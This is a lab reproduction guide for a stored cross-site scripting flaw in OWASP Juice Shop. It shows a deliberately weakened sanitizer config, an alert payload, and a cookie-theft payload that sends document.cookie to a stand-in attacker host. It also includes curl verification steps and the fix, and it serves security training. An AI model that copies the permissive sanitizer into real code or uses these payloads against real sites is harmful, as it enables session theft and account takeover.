# CWE-79 — Reproduction Steps (OWASP Juice Shop)

**Vulnerability:** Stored / Persisted Cross-Site Scripting (CWE-79)
**Location:** `lib/insecurity.ts` → function `sanitizeHtml` (line ~58)
**Root cause:** the shared HTML sanitizer is changed from safe library defaults to a permissive
config that re-enables `<img>`, `<iframe>`, event handlers (`onerror`, `onload`, `onclick`),
and the `javascript:` scheme. Because this function is shared, the flaw propagates to every
field that calls it — feedback comments, usernames, emails, product descriptions, last-login IP.

---

## Prerequisites

- OWASP Juice Shop set up locally (repo root, e.g. `.../juice-shop`).
- Node.js installed.
- The vulnerable code applied in `lib/insecurity.ts` (see "The vulnerable code" below).

---

## Part 1 — Introduce the vulnerability

### Step 1 — Open the file
```bash
cd /path/to/juice-shop
nano lib/insecurity.ts
```

### Step 2 — Find this line (~line 58)
```ts
export const sanitizeHtml = (html: string) => sanitizeHtmlLib(html)
```

### Step 3 — Replace it with this (the vulnerable version)
```ts
export const sanitizeHtml = (html: string) => sanitizeHtmlLib(html, {
  allowedTags: sanitizeHtmlLib.defaults.allowedTags.concat(['img', 'iframe']),
  allowedAttributes: Object.assign({}, sanitizeHtmlLib.defaults.allowedAttributes, {
    '*': ['class', 'style', 'onerror', 'onload', 'onclick'],
    img: ['src', 'alt', 'width', 'height', 'onerror'],
    iframe: ['src', 'width', 'height', 'frameborder']
  }),
  allowedSchemes: ['http', 'https', 'mailto', 'tel', 'javascript']
})
```

### Step 4 — Save and confirm it's in the source
```bash
grep -n "onerror" lib/insecurity.ts
```
Expected: lines ~63-64 showing `onerror` in the config. ✅

### Step 5 — Build the app
```bash
npm run build
```

### Step 6 — Confirm it compiled
```bash
grep -n "onerror" build/lib/insecurity.js
```
Expected: a match showing `onerror` in the compiled output. ✅

### Step 7 — Start the app (leave this terminal running)
```bash
npm start
```
Wait for: `Server listening on port 3000`.
> If port busy: `lsof -ti:3000 | xargs kill -9` then `npm start` again.

---

## Part 2 — Inject the XSS payload

### Step 8 — Open the app in your browser
```
http://localhost:3000
```

### Step 9 — Go to Customer Feedback
Menu (☰ top-left) → **Customer Feedback**, or go directly to:
```
http://localhost:3000/#/contact
```

### Step 10 — Submit the XSS payload
In the **Comment** field type:
```html
<img src=x onerror=alert('XSS-'+document.domain)>
```
- Pick any **star rating**.
- Solve the **CAPTCHA**.
- Click **Submit**.

---

## Part 3 — Confirm the payload was stored (server-side proof)

### Step 11 — Open a new terminal and run
```bash
curl -s http://localhost:3000/api/Feedbacks | grep -i onerror
```

**Expected (vulnerable):**
```
..."comment":"<img src=\"x\" onerror=\"alert('XSS-'+document.domain)\" />...
```
→ The `onerror` payload is stored **unsanitized** in the database. ✅

**Expected (safe/fixed):**
→ Empty / no output — the payload was stripped before storage.

---

## Part 4 — Trigger the payload in the browser

### Step 12 — Go to the About Us page
```
http://localhost:3000/#/about
```
The feedback carousel renders stored comments. If your browser shows an **alert popup**, the stored XSS executed. ✅

> **Note:** Modern Angular escapes some output at the display layer, so the alert may or may not pop visually. The authoritative proof is Step 11 — the `curl` check confirms the server stored the malicious code unsanitized, which is the actual vulnerability.

---

## Part 5 — Cookie/session theft payload (escalated impact demo)

### Step 13 — Submit a cookie-theft payload via the feedback form
```html
<img src=x onerror="fetch('http://localhost:9999/?stolen='+document.cookie)">
```
In a real attack the attacker controls `localhost:9999`. When an admin views the feedback, the script runs in the admin's browser and sends their session cookie to the attacker.

---

## Summary of what the `curl` check proves

| State | `curl` result | Meaning |
|---|---|---|
| **Vulnerable** | `onerror` present in response | payload stored unsanitized — XSS active |
| **Fixed** | empty / no onerror | payload stripped — sanitizer working |

---

## What this can exploit (impact)

- **Stored XSS** — the payload is saved to the database and fires in every viewer's browser.
- **Session/cookie theft** — a script reading `document.cookie` or `localStorage.getItem('token')` steals the victim's session.
- **Admin account takeover** — the admin moderation panel renders feedback via `bypassSecurityTrustHtml`; an attacker's payload runs in the admin's browser, granting full admin access.
- **Data theft** — any data visible in the victim's browser (orders, PII, payment info) can be exfiltrated.
- **Defacement / phishing** — inject fake login forms or redirect victims to malicious pages.
- **Worm-like spread** — one stored payload hits every user who views that page automatically.

---

## Blast radius (why one change affects many places)

`sanitizeHtml` is a shared primitive. `sanitizeSecure` delegates to it, and five write-paths call `sanitizeSecure`:

| Field | File |
|---|---|
| `Feedback.comment` | `models/feedback.ts` |
| `User.username` | `models/user.ts` |
| `User.email` | `models/user.ts` |
| `Product.description` | `models/product.ts` |
| `lastLoginIp` | `routes/saveLoginIp.ts` |

One weakened function → five injection points → all users affected.

---

## Reset / Fix

Restore the safe default in `lib/insecurity.ts` → `sanitizeHtml`, then `npm run build`.

**Vulnerable code (CWE-79):**
```ts
export const sanitizeHtml = (html: string) => sanitizeHtmlLib(html, {
  allowedTags: sanitizeHtmlLib.defaults.allowedTags.concat(['img', 'iframe']),
  allowedAttributes: Object.assign({}, sanitizeHtmlLib.defaults.allowedAttributes, {
    '*': ['class', 'style', 'onerror', 'onload', 'onclick'],
    img: ['src', 'alt', 'width', 'height', 'onerror'],
    iframe: ['src', 'width', 'height', 'frameborder']
  }),
  allowedSchemes: ['http', 'https', 'mailto', 'tel', 'javascript']
})
```

**Fixed code (secure):**
```ts
export const sanitizeHtml = (html: string) => sanitizeHtmlLib(html)
```
